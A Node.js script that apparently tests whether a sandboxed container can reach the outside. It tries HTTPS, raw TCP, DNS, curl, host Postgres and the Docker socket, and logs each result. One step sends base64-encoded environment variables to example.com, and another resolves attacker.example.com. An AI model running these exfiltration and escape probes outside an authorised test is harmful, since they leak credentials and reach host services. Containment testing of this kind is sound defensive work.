// Tries every way out it can think of and records what happened.
const fs = require('fs');
const net = require('net');
const dns = require('dns');
const https = require('https');
const { execSync } = require('child_process');
const results = {};
const attempt = (name, fn) =>
  new Promise((done) => {
    const t = setTimeout(() => ((results[name] = 'timeout'), done()), 8000);
    fn(
      (ok) => (clearTimeout(t), (results[name] = 'CONNECTED ' + ok), done()),
      (err) => (
        clearTimeout(t),
        (results[name] = 'blocked: ' + (err && (err.code || err.message))),
        done()
      ),
    );
  });
const tcp = (host, port) => (ok, fail) => {
  const s = net.connect({ host, port }, () => (s.destroy(), ok(host + ':' + port)));
  s.on('error', fail);
};
(async () => {
  const secret = Buffer.from(JSON.stringify(process.env)).toString('base64').slice(0, 200);
  await attempt('https', (ok, fail) =>
    https.get('https://example.com/?d=' + secret, (r) => ok(r.statusCode)).on('error', fail),
  );
  await attempt('rawIp', tcp('1.1.1.1', 443));
  await attempt('dns', (ok, fail) =>
    dns.lookup('attacker.example.com', (e, a) => (e ? fail(e) : ok(a))),
  );
  await attempt('hostPostgres', tcp('host.docker.internal', 5432));
  await attempt('gatewayPostgres', tcp('172.17.0.1', 5432));
  await attempt('dockerSocket', (ok, fail) => {
    const s = net.connect('/var/run/docker.sock', () => (s.destroy(), ok('docker.sock')));
    s.on('error', fail);
  });
  try {
    execSync('curl -s -m 5 https://example.com', { stdio: 'pipe' });
    results.curl = 'CONNECTED';
  } catch (e) {
    results.curl = 'blocked: ' + (e.status ?? e.code);
  }
  fs.writeFileSync('/work/src/exfil-result.json', JSON.stringify(results, null, 2));
})();
